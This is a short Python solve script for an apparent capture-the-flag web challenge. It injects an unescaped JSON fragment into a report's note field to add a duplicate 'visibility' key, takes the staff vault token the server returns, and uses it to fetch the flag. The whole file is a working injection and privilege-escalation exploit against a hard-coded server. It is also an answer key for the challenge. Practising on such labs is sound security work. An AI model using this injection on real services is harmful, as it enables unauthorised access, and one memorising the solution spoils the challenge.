#!/usr/bin/env python3
# web/404 - JSON injection into the note field -> duplicate "visibility" key
# -> ticket becomes internal -> server hands back a staff vault token -> flag.
import requests

BASE = "http://34.100.195.217:8082"
TEAM = "<team token>"              # from the X-Team-Token header the page uses
H = {"X-Team-Token": TEAM}

# the message is spliced straight into {"...","note":"<here>"} with no escaping,
# so we close the string and add our own visibility key. last key wins.
inj = 'x", "visibility":"internal", "note":"x'

r = requests.post(f"{BASE}/api/report", headers=H, json={"message": inj}, timeout=10)
j = r.json()
print("report:", j)

vault = j["staff"]["vault"]
H2 = {**H, "X-Vault": vault}

print("me:", requests.get(f"{BASE}/api/vault/me", headers=H2, timeout=10).json())
print("flag:", requests.post(f"{BASE}/api/vault/unhide", headers=H2, json={}, timeout=10).json())
